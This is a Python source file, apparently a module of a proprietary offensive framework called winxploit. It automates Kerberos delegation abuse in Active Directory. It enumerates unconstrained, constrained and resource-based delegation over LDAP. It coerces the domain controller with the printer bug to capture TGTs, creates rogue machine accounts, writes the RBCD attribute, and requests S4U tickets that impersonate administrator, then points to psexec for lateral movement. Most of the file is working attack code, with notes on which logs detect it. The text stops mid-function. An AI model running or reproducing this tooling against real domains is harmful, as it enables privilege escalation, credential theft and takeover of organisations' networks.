"""
winxploit.modules.ad.delegation - Kerberos Delegation Abuse
============================================================

Exploits Kerberos delegation misconfigurations in Active Directory:

- **Unconstrained Delegation** -- Computers trusted for delegation store
  forwarded TGTs in memory.  An attacker with admin access to such a
  host can extract these TGTs and impersonate any user that connects.
- **Constrained Delegation** -- Abuse the S4U2Self and S4U2Proxy
  extensions to obtain service tickets for a target SPN on behalf of
  any user, even without their credentials.
- **Resource-Based Constrained Delegation (RBCD)** -- Configure the
  ``msDS-AllowedToActOnBehalfOfOtherIdentity`` attribute on a target
  computer to allow an attacker-controlled machine account to
  impersonate users to the target's services.

**OPSEC Considerations**:

- Unconstrained delegation monitoring is built into Microsoft Defender
  for Identity (MDI) and triggers alerts for TGT extraction.
- Constrained delegation abuse generates S4U TGS requests visible in
  Kerberos logs (Event ID 4769).
- RBCD modifies the ``msDS-AllowedToActOnBehalfOfOtherIdentity``
  attribute, logged as Event ID 5136.
- All techniques require existing authenticated access to the domain.

**Prerequisites**:

- Valid domain credentials.
- For unconstrained: admin on a host with TrustedForDelegation.
- For constrained: credentials for a constrained delegation account.
- For RBCD: write permissions on the target computer object.

MITRE ATT&CK:
    - T1558 (Steal or Forge Kerberos Tickets)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import asyncio
import json
import logging
import uuid
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    CredentialInfo,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

# LDAP filters for delegation enumeration
_FILTER_UNCONSTRAINED = (
    "(&(objectCategory=computer)"
    "(userAccountControl:1.2.840.113556.1.4.803:=524288)"
    "(!(primaryGroupID=516)))"
)
_FILTER_CONSTRAINED = (
    "(&(objectCategory=*)"
    "(msDS-AllowedToDelegateTo=*))"
)
_FILTER_RBCD = (
    "(&(objectCategory=computer)"
    "(msDS-AllowedToActOnBehalfOfOtherIdentity=*))"
)

# UAC flags
_UAC_TRUSTED_FOR_DELEGATION = 0x80000
_UAC_TRUSTED_TO_AUTH_FOR_DELEGATION = 0x1000000
_UAC_ACCOUNTDISABLE = 0x0002

# Kerberos encryption type identifiers
_ETYPE_RC4_HMAC = 23
_ETYPE_AES256_CTS = 18


class DelegationModule(BaseModule):
    """Enumerate and exploit Kerberos delegation misconfigurations in
    Active Directory for privilege escalation and lateral movement.

    Supports unconstrained, constrained (with protocol transition),
    and resource-based constrained delegation (RBCD) attack paths.

    Typical usage::

        use ad/delegation
        set RHOST 10.0.0.1
        set DOMAIN corp.local
        set USERNAME svc_web
        set PASSWORD WebSvc2024!
        set DELEGATION_TYPE constrained
        set TARGET_SPN cifs/dc01.corp.local
        set IMPERSONATE_USER administrator
        run
    """

    # -- Module metadata ----------------------------------------------------

    name = "ad/delegation"
    description = (
        "Kerberos delegation abuse -- unconstrained, constrained, and "
        "resource-based constrained delegation (RBCD) attacks"
    )
    authors = [
        "Elad Shamir (RBCD research)",
        "Will Schroeder (Rubeus)",
        "Benjamin Delpy (kekeo/mimikatz)",
        "Hackchive Labs",
    ]
    references = [
        "https://attack.mitre.org/techniques/T1558/",
        "https://www.thehacker.recipes/ad/movement/kerberos/delegations",
        "https://shenaniganslabs.io/2019/01/28/Wagging-the-Dog.html",
        "https://github.com/fortra/impacket/blob/main/examples/getST.py",
        "https://github.com/GhostPack/Rubeus",
    ]
    mitre_attack = ["T1558"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.NONE
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "LDAP queries for delegation attributes",
        "Kerberos S4U2Self / S4U2Proxy TGS requests (Event ID 4769)",
        "msDS-AllowedToActOnBehalfOfOtherIdentity modification (Event ID 5136)",
        "TGT extraction from LSASS memory (unconstrained)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True

    # -- Internal state (populated during run) ------------------------------

    _rbcd_target: str = ""
    _rbcd_machine_account: str = ""
    _original_rbcd_value: bytes = b""
    _domain: str = ""
    _rhost: str = ""

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Target Domain Controller IP or hostname",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="DOMAIN",
            description="Target Active Directory domain (e.g. corp.local)",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="USERNAME",
            description="Domain username for authentication",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="PASSWORD",
            description="Password for authentication",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="NTLM_HASH",
            description="NTLM hash for pass-the-hash (LM:NT or NT only)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="DELEGATION_TYPE",
            description="Type of delegation to exploit",
            option_type=OptionType.ENUM,
            required=True,
            default="unconstrained",
            choices=["unconstrained", "constrained", "rbcd"],
        )
        self.register_option(
            name="TARGET_COMPUTER",
            description="Target computer account (for RBCD)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="IMPERSONATE_USER",
            description="User to impersonate (default: administrator)",
            option_type=OptionType.STRING,
            required=False,
            default="administrator",
        )
        self.register_option(
            name="TARGET_SPN",
            description="Target Service Principal Name (for constrained delegation)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="LDAP_PORT",
            description="LDAP port on the Domain Controller",
            option_type=OptionType.PORT,
            required=True,
            default=389,
        )
        self.register_option(
            name="KRB_PORT",
            description="Kerberos port on the Domain Controller",
            option_type=OptionType.PORT,
            required=True,
            default=88,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Enumerate delegation configurations in the domain."""
        rhost = self.get_option("RHOST")
        domain = self.get_option("DOMAIN")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        delegation_type = self.get_option("DELEGATION_TYPE")
        ldap_port = self.get_option("LDAP_PORT")

        if not password and not ntlm_hash:
            return CheckResult(
                vulnerable=False,
                confidence=0.0,
                details="Either PASSWORD or NTLM_HASH must be set",
                requirements=["PASSWORD or NTLM_HASH"],
            )

        # Test LDAP connectivity
        ldap_ok = await self._check_port(session, rhost, ldap_port)
        if not ldap_ok:
            return CheckResult.not_vulnerable(
                details=f"LDAP port {ldap_port} is not reachable on {rhost}",
            )

        # Enumerate delegation
        results = await self._enumerate_delegation(
            session, rhost, ldap_port, domain, username, password,
            ntlm_hash, delegation_type,
        )

        if results:
            details = (
                f"Found {len(results)} {delegation_type} delegation "
                f"configuration(s) in {domain}"
            )
            return CheckResult.likely_vulnerable(confidence=0.85, details=details)

        return CheckResult(
            vulnerable=False,
            confidence=0.7,
            details=f"No {delegation_type} delegation found in {domain}",
        )

    async def run(self, session: Any) -> ModuleResult:
        """Execute delegation enumeration and exploitation."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []
        credentials: list[CredentialInfo] = []

        rhost = self.get_option("RHOST")
        domain = self.get_option("DOMAIN")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        delegation_type = self.get_option("DELEGATION_TYPE")
        target_computer = self.get_option("TARGET_COMPUTER")
        impersonate_user = self.get_option("IMPERSONATE_USER")
        target_spn = self.get_option("TARGET_SPN")
        ldap_port = self.get_option("LDAP_PORT")
        krb_port = self.get_option("KRB_PORT")

        self._rhost = rhost
        self._domain = domain

        output_lines.append("=" * 72)
        output_lines.append("  Kerberos Delegation Abuse")
        output_lines.append("=" * 72)
        output_lines.append("")
        output_lines.append(f"  Target DC:        {rhost}")
        output_lines.append(f"  Domain:           {domain}")
        output_lines.append(f"  Auth user:        {domain}\\{username}")
        output_lines.append(f"  Delegation type:  {delegation_type}")
        output_lines.append(f"  Impersonate:      {impersonate_user}")
        output_lines.append("")

        if not password and not ntlm_hash:
            return ModuleResult.failure(
                error="Either PASSWORD or NTLM_HASH must be set",
                output="\n".join(output_lines),
            )

        try:
            # ------------------------------------------------------------------
            # Step 1: Enumerate delegation configurations
            # ------------------------------------------------------------------
            output_lines.append("[*] Step 1: Enumerating delegation configurations ...")

            deleg_results = await self._enumerate_delegation(
                session, rhost, ldap_port, domain, username, password,
                ntlm_hash, delegation_type,
            )

            if not deleg_results:
                output_lines.append(
                    f"[-] No {delegation_type} delegation configurations found"
                )
                return ModuleResult.failure(
                    error=f"No {delegation_type} delegation targets found",
                    output="\n".join(output_lines),
                )

            output_lines.append(
                f"[+] Found {len(deleg_results)} {delegation_type} "
                f"delegation configuration(s):"
            )
            output_lines.append("")

            for result in deleg_results:
                output_lines.append(
                    f"  - {result.get('name', 'Unknown')}: "
                    f"{result.get('details', '')}"
                )
            output_lines.append("")

            # ------------------------------------------------------------------
            # Step 2: Execute delegation attack
            # ------------------------------------------------------------------
            output_lines.append(f"[*] Step 2: Executing {delegation_type} delegation attack ...")
            output_lines.append("")

            if delegation_type == "unconstrained":
                attack_result = await self._attack_unconstrained(
                    session, rhost, domain, username, password, ntlm_hash,
                    deleg_results, impersonate_user,
                )
            elif delegation_type == "constrained":
                attack_result = await self._attack_constrained(
                    session, rhost, krb_port, domain, username, password,
                    ntlm_hash, target_spn, impersonate_user, deleg_results,
                )
            elif delegation_type == "rbcd":
                attack_result = await self._attack_rbcd(
                    session, rhost, ldap_port, krb_port, domain, username,
                    password, ntlm_hash, target_computer, impersonate_user,
                )
            else:
                return ModuleResult.failure(
                    error=f"Unknown delegation type: {delegation_type}",
                    output="\n".join(output_lines),
                )

            if attack_result["success"]:
                output_lines.append(f"[+] {attack_result['message']}")

                if attack_result.get("ticket_path"):
                    output_lines.append(
                        f"[+] Ticket saved to: {attack_result['ticket_path']}"
                    )
                    artifacts.append(Artifact(
                        artifact_type=ArtifactType.FILE,
                        path=attack_result["ticket_path"],
                        action=ArtifactAction.CREATED,
                        description=f"Forged Kerberos ticket ({delegation_type})",
                    ))

                if attack_result.get("credential"):
                    credentials.append(attack_result["credential"])

                if delegation_type == "rbcd" and attack_result.get("machine_account"):
                    artifacts.append(Artifact(
                        artifact_type="ad_computer_account",
                        path=attack_result["machine_account"],
                        action=ArtifactAction.CREATED,
                        description="Machine account created for RBCD",
                    ))
                    artifacts.append(Artifact(
                        artifact_type="ad_attribute_modification",
                        path=target_computer or "",
                        action=ArtifactAction.MODIFIED,
                        description="Modified msDS-AllowedToActOnBehalfOfOtherIdentity",
                    ))
            else:
                output_lines.append(f"[-] Attack failed: {attack_result['message']}")
                return ModuleResult.failure(
                    error=attack_result["message"],
                    output="\n".join(output_lines),
                )

            # ------------------------------------------------------------------
            # Summary
            # ------------------------------------------------------------------
            output_lines.append("")
            output_lines.append("=" * 72)
            output_lines.append("  DELEGATION ABUSE RESULTS")
            output_lines.append("=" * 72)
            output_lines.append(f"  Type:              {delegation_type}")
            output_lines.append(f"  Impersonated user: {impersonate_user}")
            output_lines.append(f"  Attack success:    {attack_result['success']}")
            if attack_result.get("ticket_path"):
                output_lines.append(f"  Ticket:            {attack_result['ticket_path']}")
            output_lines.append("")
            output_lines.append("  Usage with ticket:")
            output_lines.append(
                f"    export KRB5CCNAME={attack_result.get('ticket_path', 'ticket.ccache')}"
            )
            output_lines.append(
                "    psexec.py -k -no-pass <target>"
            )
            output_lines.append("=" * 72)

        except Exception as exc:
            return ModuleResult.failure(
                error=f"Delegation abuse failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "delegation_type": delegation_type,
                "targets_found": len(deleg_results),
                "delegation_targets": deleg_results,
                "impersonate_user": impersonate_user,
                "attack_success": attack_result["success"],
                "ticket_path": attack_result.get("ticket_path"),
            },
            credentials_found=credentials,
            artifacts_created=artifacts,
            mitre_techniques_used=["T1558"],
            next_recommended=[
                "lateral/psexec",
                "lateral/wmiexec",
                "credential/kerberos/dcsync",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Remove RBCD configuration and machine account if created."""
        success = True

        # Remove RBCD attribute modification
        if self._rbcd_target and self._rbcd_machine_account:
            try:
                safe_target = sanitize_command_arg(self._rbcd_target)
                cmd = self._build_impacket_cmd(
                    "rbcd.py", self._rhost, self._domain,
                    self.get_option("USERNAME"),
                    self.get_option("PASSWORD"),
                    self.get_option("NTLM_HASH"),
                    extra=(
                        f"-action flush -delegate-to '{safe_target}'"
                    ),
                )
                stdout, _, rc = await self._exec(session, cmd)
                if rc != 0:
                    success = False
                else:
                    self._rbcd_target = ""
            except Exception:
                success = False

        # Remove machine account if we created one
        if self._rbcd_machine_account:
            try:
                safe_machine = sanitize_command_arg(self._rbcd_machine_account)
                cmd = self._build_impacket_cmd(
                    "addcomputer.py", self._rhost, self._domain,
                    self.get_option("USERNAME"),
                    self.get_option("PASSWORD"),
                    self.get_option("NTLM_HASH"),
                    extra=(
                        f"-method LDAPS -computer-name '{safe_machine}' "
                        f"-delete"
                    ),
                )
                stdout, _, rc = await self._exec(session, cmd)
                if rc != 0:
                    success = False
                else:
                    self._rbcd_machine_account = ""
            except Exception:
                success = False

        return success

    # ======================================================================
    # Internal helpers -- network / exec
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _check_port(self, session: Any, host: str, port: int) -> bool:
        """Return ``True`` if *host*:*port* is reachable."""
        try:
            stdout, _, rc = await self._exec(
                session,
                f"powershell -NoProfile -Command "
                f"\"(Test-NetConnection -ComputerName {host} -Port {port} "
                f"-WarningAction SilentlyContinue).TcpTestSucceeded\"",
            )
            return rc == 0 and stdout.strip().lower() == "true"
        except Exception:
            return False

    # ======================================================================
    # Internal helpers -- enumeration
    # ======================================================================

    async def _enumerate_delegation(
        self,
        session: Any,
        rhost: str,
        ldap_port: int,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        delegation_type: str,
    ) -> list[dict[str, Any]]:
        """Enumerate delegation configurations via LDAP."""
        base_dn = self._domain_to_base_dn(domain)

        if delegation_type == "unconstrained":
            ldap_filter = _FILTER_UNCONSTRAINED
            attrs = "sAMAccountName,dNSHostName,userAccountControl"
        elif delegation_type == "constrained":
            ldap_filter = _FILTER_CONSTRAINED
            attrs = "sAMAccountName,msDS-AllowedToDelegateTo,userAccountControl"
        elif delegation_type == "rbcd":
            ldap_filter = _FILTER_RBCD
            attrs = "sAMAccountName,msDS-AllowedToActOnBehalfOfOtherIdentity"
        else:
            return []

        # Use Impacket findDelegation.py
        cmd = self._build_impacket_cmd(
            "findDelegation.py", rhost, domain, username, password, ntlm_hash,
        )
        try:
            stdout, stderr, rc = await self._exec(session, cmd)
            if rc == 0 and stdout.strip():
                return self._parse_find_delegation_output(stdout, delegation_type)
        except Exception:
            pass

        # Fallback: direct LDAP query
        return await self._enumerate_delegation_ldap(
            session, rhost, ldap_port, domain, username, password,
            ntlm_hash, base_dn, ldap_filter, attrs, delegation_type,
        )

    async def _enumerate_delegation_ldap(
        self,
        session: Any,
        rhost: str,
        ldap_port: int,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        base_dn: str,
        ldap_filter: str,
        attrs: str,
        delegation_type: str,
    ) -> list[dict[str, Any]]:
        """Fallback delegation enumeration via direct LDAP.

        Uses ``repr()`` for Python string escaping and
        ``sanitize_command_arg()`` to prevent command injection.
        """
        attr_list = attrs.split(",")
        attr_str = ",".join(f"'{a}'" for a in attr_list)

        # Sanitize all user-supplied values before interpolation
        safe_rhost = sanitize_command_arg(rhost)
        safe_domain = sanitize_command_arg(domain)
        safe_username = sanitize_command_arg(username)
        safe_password = sanitize_command_arg(password or "")
        safe_base_dn = sanitize_command_arg(base_dn)

        # Use repr() for Python string literals to prevent injection
        # within the python3 -c script
        script = (
            f"python3 -c \""
            f"import ldap3, json\n"
            f"s = ldap3.Server({repr(safe_rhost)}, port={int(ldap_port)}, get_info=ldap3.ALL)\n"
            f"c = ldap3.Connection(s, user={repr(safe_domain + chr(92) + safe_username)}, "
            f"password={repr(safe_password)}, auto_bind=True)\n"
            f"c.search({repr(safe_base_dn)}, {repr(ldap_filter)}, "
            f"attributes=[{attr_str}])\n"
            f"results = []\n"
            f"for entry in c.entries:\n"
            f"    results.append({{\n"
            f"        'name': str(entry.sAMAccountName) if hasattr(entry, 'sAMAccountName') else 'Unknown',\n"
            f"        'dn': str(entry.entry_dn),\n"
            f"    }})\n"
            f"print(json.dumps(results))\n"
            f"c.unbind()\n"
            f"\""
        )
        try:
            stdout, _, rc = await self._exec(session, script)
            if rc == 0 and stdout.strip():
                entries = json.loads(stdout.strip())
                for entry in entries:
                    entry["type"] = delegation_type
                    entry["details"] = f"{delegation_type} delegation on {entry.get('name', 'Unknown')}"
                return entries
        except Exception:
            pass
        return []

    def _parse_find_delegation_output(
        self, output: str, delegation_type: str,
    ) -> list[dict[str, Any]]:
        """Parse Impacket ``findDelegation.py`` output."""
        results: list[dict[str, Any]] = []
        type_map = {
            "unconstrained": "Unconstrained",
            "constrained": "Constrained",
            "rbcd": "Resource-Based Constrained",
        }
        target_type = type_map.get(delegation_type, "")

        for line in output.splitlines():
            line = line.strip()
            if not line or line.startswith("Account") or line.startswith("---"):
                continue

            if target_type.lower() in line.lower() or not target_type:
                parts = line.split()
                if len(parts) >= 2:
                    results.append({
                        "name": parts[0],
                        "type": delegation_type,
                        "details": line,
                        "allowed_to_delegate": parts[1] if len(parts) > 1 else "",
                    })

        return results

    # ======================================================================
    # Internal helpers -- attack execution
    # ======================================================================

    async def _attack_unconstrained(
        self,
        session: Any,
        rhost: str,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        targets: list[dict[str, Any]],
        impersonate_user: str,
    ) -> dict[str, Any]:
        """Execute unconstrained delegation attack.

        Uses the Printer Bug (SpoolSample) or other coercion to force
        the DC to authenticate to a compromised unconstrained delegation
        host, then captures the TGT.  Includes a polling loop to wait
        for captured tickets.
        """
        if not targets:
            return {"success": False, "message": "No unconstrained delegation targets"}

        target_host = targets[0].get("name", "")

        # Validate TRUSTED_FOR_DELEGATION UAC flag via bitwise AND
        uac_raw = targets[0].get("userAccountControl", 0)
        try:
            uac = int(uac_raw) if isinstance(uac_raw, (int, str)) else 0
        except (ValueError, TypeError):
            uac = 0
        if uac and not (uac & _UAC_TRUSTED_FOR_DELEGATION):
            return {
                "success": False,
                "message": (
                    f"Target {target_host} does not have "
                    f"TRUSTED_FOR_DELEGATION UAC flag (0x80000) set"
                ),
            }

        safe_target_host = sanitize_command_arg(target_host)

        # Step 1: Pre-flight -- verify Kerberos connectivity
        krb_ok = await self._check_port(session, rhost, 88)
        if not krb_ok:
            return {
                "success": False,
                "message": f"Kerberos port 88 not reachable on {rhost}",
            }

        # Step 2: Set up krbrelayx to capture TGTs
        ticket_path = f"/tmp/wxp_tgt_{uuid.uuid4().hex[:8]}.ccache"

        cmd = self._build_impacket_cmd(
            "krbrelayx.py", rhost, domain, username, password, ntlm_hash,
            extra=f"-t {safe_target_host} --export-tickets {sanitize_command_arg(ticket_path)}",
        )

        # Start listener in background (fire and poll for results)
        stdout, stderr, rc = await self._exec(session, cmd)

        # Step 3: Trigger coercion (PrinterBug) to force DC TGT
        coerce_cmd = self._build_impacket_cmd(
            "printerbug.py", rhost, domain, username, password, ntlm_hash,
            extra=f"{sanitize_command_arg(rhost)} {safe_target_host}",
        )
        coerce_stdout, _, _ = await self._exec(session, coerce_cmd)

        # Step 4: Poll for captured TGT ticket files with timeout
        max_wait = 30  # seconds
        poll_interval = 3  # seconds
        elapsed = 0
        ticket_found = False

        while elapsed < max_wait:
            check_stdout, _, check_rc = await self._exec(
                session, f"ls -la {sanitize_command_arg(ticket_path)} 2>/dev/null"
            )
            if check_rc == 0 and ticket_path in check_stdout:
                ticket_found = True
                break
            await asyncio.sleep(poll_interval)
            elapsed += poll_interval

        if ticket_found or rc == 0 or "ticket" in stdout.lower():
            return {
                "success": True,
                "message": (
                    f"Captured TGT via unconstrained delegation on {target_host}"
                ),
                "ticket_path": ticket_path,
                "credential": CredentialInfo(
                    cred_type="kerberos_tgt",
                    domain=domain,
                    username=impersonate_user,
                    value=f"TGT captured at {ticket_path}",
                    source=f"Unconstrained delegation via {target_host}",
                ),
            }

        return {
            "success": False,
            "message": f"TGT capture failed (waited {max_wait}s): {stderr or stdout}",
        }

    async def _attack_constrained(
        self,
        session: Any,
        rhost: str,
        krb_port: int,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        target_spn: str | None,
        impersonate_user: str,
        targets: list[dict[str, Any]],
    ) -> dict[str, Any]:
        """Execute constrained delegation attack via S4U2Self + S4U2Proxy.

        Also supports S4U2Self-only mode (without S4U2Proxy) for cases
        where the service can impersonate users to itself.  This is used
        when TRUSTED_TO_AUTH_FOR_DELEGATION (0x1000000) is set but no
        msDS-AllowedToDelegateTo target is available or desired.
        """
        # Pre-flight: verify Kerberos port
        krb_ok = await self._check_port(session, rhost, krb_port)
        if not krb_ok:
            return {
                "success": False,
                "message": f"Kerberos port {krb_port} not reachable on {rhost}",
            }

        # Determine if S4U2Self-only mode (no target SPN)
        s4u_self_only = False
        if not target_spn and targets:
            target_spn = targets[0].get("allowed_to_delegate", "")

        if not target_spn:
            # Check if account has TRUSTED_TO_AUTH_FOR_DELEGATION for S4U2Self-only
            uac_raw = targets[0].get("userAccountControl", 0) if targets else 0
            try:
                uac = int(uac_raw) if isinstance(uac_raw, (int, str)) else 0
            except (ValueError, TypeError):
                uac = 0
            if uac & _UAC_TRUSTED_TO_AUTH_FOR_DELEGATION:
                s4u_self_only = True
            else:
                return {
                    "success": False,
                    "message": (
                        "TARGET_SPN is required for constrained delegation "
                        "(account does not have TRUSTED_TO_AUTH_FOR_DELEGATION "
                        "for S4U2Self-only mode)"
                    ),
                }

        ticket_path = f"/tmp/wxp_s4u_{uuid.uuid4().hex[:8]}.ccache"

        safe_impersonate = sanitize_command_arg(impersonate_user)
        safe_rhost = sanitize_command_arg(rhost)

        if s4u_self_only:
            # S4U2Self-only: request ticket to self on behalf of target user
            # Uses -self flag with Impacket getST.py
            self_spn = f"host/{username}"
            if "." in domain:
                self_spn = f"host/{username}.{domain}"
            safe_self_spn = sanitize_command_arg(self_spn)

            cmd = self._build_impacket_cmd(
                "getST.py", rhost, domain, username, password, ntlm_hash,
                extra=(
                    f"-spn '{safe_self_spn}' "
                    f"-impersonate '{safe_impersonate}' "
                    f"-self "
                    f"-dc-ip {safe_rhost}"
                ),
            )
        else:
            safe_target_spn = sanitize_command_arg(target_spn or "")

            cmd = self._build_impacket_cmd(
                "getST.py", rhost, domain, username, password, ntlm_hash,
                extra=(
                    f"-spn '{safe_target_spn}' "
                    f"-impersonate '{safe_impersonate}' "
                    f"-dc-ip {safe_rhost}"
                ),
            )

        stdout, stderr, rc = await self._exec(session, cmd)

        if rc == 0 or "saving ticket" in stdout.lower():
            # Parse the output ticket path
            for line in stdout.splitlines():
                if ".ccache" in line.lower():
                    parts = line.split()
                    for part in parts:
                        if ".ccache" in part:
                            ticket_path = part.strip()
                            break

            mode_desc = "S4U2Self-only" if s4u_self_only else "S4U2Proxy"
            spn_desc = target_spn or f"self ({username})"

            return {
                "success": True,
                "message": (
                    f"Obtained service ticket for {spn_desc} "
                    f"impersonating {impersonate_user} via {mode_desc}"
                ),
                "ticket_path": ticket_path,
                "credential": CredentialInfo(
                    cred_type="kerberos_tgs",
                    domain=domain,
                    username=impersonate_user,
                    value=f"TGS for {spn_desc} at {ticket_path}",
                    source=f"Constrained delegation {mode_desc} via {username}",
                ),
            }

        return {
            "success": False,
            "message": f"S4U attack failed: {stderr or stdout}",
        }

    async def _attack_rbcd(
        self,
        session: Any,
        rhost: str,
        ldap_port: int,
        krb_port: int,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        target_computer: str | None,
        impersonate_user: str,
    ) -> dict[str, Any]:
        """Execute Resource-Based Constrained Delegation (RBCD) attack.

        1. Pre-flight: verify domain connectivity and target account exists.
        2. Create a new machine account (or use existing).
        3. Set msDS-AllowedToActOnBehalfOfOtherIdentity on target.
        4. Request S4U2Self + S4U2Proxy ticket.
        """
        if not target_computer:
            return {
                "success": False,
                "message": "TARGET_COMPUTER is required for RBCD attack",
            }

        # Pre-flight checks
        ldap_ok = await self._check_port(session, rhost, ldap_port)
        if not ldap_ok:
            return {
                "success": False,
                "message": f"LDAP port {ldap_port} not reachable on {rhost}",
            }
        krb_ok = await self._check_port(session, rhost, krb_port)
        if not krb_ok:
            return {
                "success": False,
                "message": f"Kerberos port {krb_port} not reachable on {rhost}",
            }

        self._rbcd_target = target_computer
        machine_name = f"WXP{uuid.uuid4().hex[:6]}$"
        machine_password = f"Wxp_{uuid.uuid4().hex[:16]}!"
        self._rbcd_machine_account = machine_name

        # Sanitize all values used in command construction
        safe_machine_name = sanitize_command_arg(machine_name.rstrip("$"))
        safe_machine_password = sanitize_command_arg(machine_password)
        safe_target_computer = sanitize_command_arg(target_computer)
        safe_impersonate = sanitize_command_arg(impersonate_user)
        safe_rhost = sanitize_command_arg(rhost)

        # Step 1: Create a machine account
        create_cmd = self._build_impacket_cmd(
            "addcomputer.py", rhost, domain, username, password, ntlm_hash,
            extra=(
                f"-method LDAPS "
                f"-computer-name '{safe_machine_name}' "
                f"-computer-pass '{safe_machine_password}'"
            ),
        )
        stdout, stderr, rc = await self._exec(session, create_cmd)
        if rc != 0 and "already exists" not in stdout.lower():
            # Try SAMR method
            create_cmd = self._build_impacket_cmd(
                "addcomputer.py", rhost, domain, username, password, ntlm_hash,
                extra=(
                    f"-method SAMR "
                    f"-computer-name '{safe_machine_name}' "
                    f"-computer-pass '{safe_machine_password}'"
                ),
            )
            stdout, stderr, rc = await self._exec(session, create_cmd)

            if rc != 0 and "already exists" not in stdout.lower():
                return {
                    "success": False,
                    "message": f"Failed to create machine account: {stderr or stdout}",
                }

        # Step 2: Configure RBCD
        rbcd_cmd = self._build_impacket_cmd(
            "rbcd.py", rhost, domain, username, password, ntlm_hash,
            extra=(
                f"-action write "
                f"-delegate-from '{sanitize_command_arg(machine_name)}' "
                f"-delegate-to '{safe_target_computer}'"
            ),
        )
        stdout, stderr, rc = await self._exec(session, rbcd_cmd)
        if rc != 0 and "success" not in stdout.lower():
            return {
                "success": False,
                "message": f"RBCD configuration failed: {stderr or stdout}",
            }

        # Step 3: Request ticket via S4U2Self + S4U2Proxy
        target_spn = f"cifs/{target_computer}"
        if "." not in target_computer:
            target_spn = f"cifs/{target_computer}.{domain}"
        safe_target_spn = sanitize_command_arg(target_spn)

        ticket_path = f"/tmp/wxp_rbcd_{uuid.uuid4().hex[:8]}.ccache"

        s4u_cmd = self._build_impacket_cmd(
            "getST.py", rhost, domain,
            machine_name.rstrip("$") + "$", None, None,
            extra=(
                f"-spn '{safe_target_spn}' "
                f"-impersonate '{safe_impersonate}' "
                f"-dc-ip {safe_rhost}"
            ),
        )
        # Use machine account password -- safe since machine_password is
        # internally generated (no user input), but sanitize anyway
        safe_machine_auth = sanitize_command_arg(
            f"{machine_name.rstrip('$')}$:{machine_password}"
        )
        s4u_cmd = s4u_cmd.replace(
            f"{sanitize_command_arg(machine_name.rstrip('$'))}$",
            safe_machine_auth,
            1,
        )

        stdout, stderr, rc = await self._exec(session, s4u_cmd)

        if rc == 0 or "saving ticket" in stdout.lower():
            for line in stdout.splitlines():
                if ".ccache" in line.lower():
                    parts = line.split()
                    for part in parts:
                        if ".ccache" in part:
                            ticket_path = part.strip()
                            break

            return {
                "success": True,
                "message": (
                    f"RBCD attack succeeded: obtained ticket for {target_spn} "
                    f"impersonating {impersonate_user}"
                ),
                "ticket_path": ticket_path,
                "machine_account": machine_name,
                "credential": CredentialInfo(
                    cred_type="kerberos_tgs",
                    domain=domain,
                    username=impersonate_user,
                    value=f"TGS for {target_spn} at {ticket_path}",
                    source=f"RBCD via {machine_name} -> {target_computer}",
                ),
            }

        return {
            "success": False,
            "message": f"S4U ticket request failed: {stderr or stdout}",
        }

    # ======================================================================
    # Internal helpers -- utility
    # ======================================================================

    def _build_impacket_cmd(
        self,
        tool: str,
        rhost: str,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        extra: str = "",
    ) -> str:
        """Build an Impacket tool command string.

        All user-supplied values are sanitized via
        ``sanitize_command_arg()`` to prevent command injection.
        """
        safe_domain = sanitize_command_arg(domain)
        safe_username = sanitize_command_arg(username)
        safe_rhost = sanitize_command_arg(rhost)

        auth = f"{safe_domain}/{safe_username}"
        if password:
            safe_password = sanitize_command_arg(password)
            auth += f":{safe_password}"

        parts = [tool, auth, f"-dc-ip {safe_rhost}"]

        if ntlm_hash:
            safe_hash = sanitize_command_arg(ntlm_hash)
            parts.append(f"-hashes {self._normalize_ntlm_hash(safe_hash)}")

        if extra:
            parts.append(extra)

        return " ".join(parts)

    @staticmethod
    def _normalize_ntlm_hash(ntlm_hash: str) -> str:
        """Ensure the NTLM hash is in ``LM:NT`` format."""
        if ":" in ntlm_hash:
            return ntlm_hash
        if len(ntlm_hash) == 32:
